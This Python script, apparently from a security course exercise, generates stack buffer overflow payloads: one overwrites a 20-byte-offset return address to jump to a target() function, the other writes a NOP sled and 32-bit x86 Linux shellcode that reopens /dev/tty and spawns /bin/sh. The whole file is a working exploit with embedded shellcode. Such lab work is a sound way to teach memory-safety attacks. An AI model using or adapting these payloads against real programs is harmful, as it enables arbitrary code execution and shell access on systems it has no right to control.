#!/usr/bin/env python3
import sys
import struct

# Offset to the return address on the stack:
# buf (8 bytes) + local vars (8 bytes) + saved %ebp (4 bytes) = 20 bytes
OFFSET = 20

# Shellcode: opens /dev/tty and executes /bin/sh (32-bit x86 Linux)
shellcode = (
    b"\x31\xc0\x31\xdb\xb0\x06\xcd\x80"
    b"\x53\x68/tty\x68/dev\x89\xe3\x31\xc9"
    b"\x66\xb9\x12\x27\xb0\x05\xcd\x80"
    b"\x31\xc0\x50\x68//sh\x68/bin\x89\xe3"
    b"\x50\x53\x89\xe1\x99\xb0\x0b\xcd\x80"
)

def parse_hex_address(hex_str):
    """Parse a hex address string (with or without 0x prefix).
    Validates it fits in a 32-bit unsigned integer."""
    try:
        addr = int(hex_str, 16)
    except ValueError:
        print(f"Error: '{hex_str}' is not a valid hex address.")
        sys.exit(1)
    if addr < 0 or addr > 0xFFFFFFFF:
        print(f"Error: address 0x{addr:x} does not fit in 32 bits.")
        sys.exit(1)
    return addr

if len(sys.argv) < 2:
    print("Usage: python3 attack.py <target_address_hex>")
    print("       python3 attack.py shellcode <guessed_address_hex>")
    sys.exit(1)

if sys.argv[1] == "shellcode":
    # Part 2: Shellcode injection payload
    if len(sys.argv) != 3:
        print("Usage: python3 attack.py shellcode <guessed_address_hex>")
        sys.exit(1)

    guessed_addr = parse_hex_address(sys.argv[2])

    # Stack layout after overflow:
    # [padding: 20 bytes] [return address: 4 bytes] [NOP sled: 100 bytes] [shellcode]
    # The return address is overwritten with guessed_addr, which points
    # somewhere into the NOP sled. The CPU slides through NOPs and hits shellcode.
    nop_sled = b"\x90" * 100
    payload  = b"A" * OFFSET
    payload += struct.pack("<I", guessed_addr)
    payload += nop_sled
    payload += shellcode

    with open("shell_string", "wb") as f:
        f.write(payload)
    print(f"shell_string created (return addr = 0x{guessed_addr:08x})")

else:
    # Part 1: Redirect execution to target()
    target_addr = parse_hex_address(sys.argv[1])

    # Stack layout after overflow:
    # [padding: 20 bytes] [return address: 4 bytes (= target() address)]
    payload  = b"A" * OFFSET
    payload += struct.pack("<I", target_addr)

    with open("attack_string", "wb") as f:
        f.write(payload)
    print(f"attack_string created (return addr = 0x{target_addr:08x})")
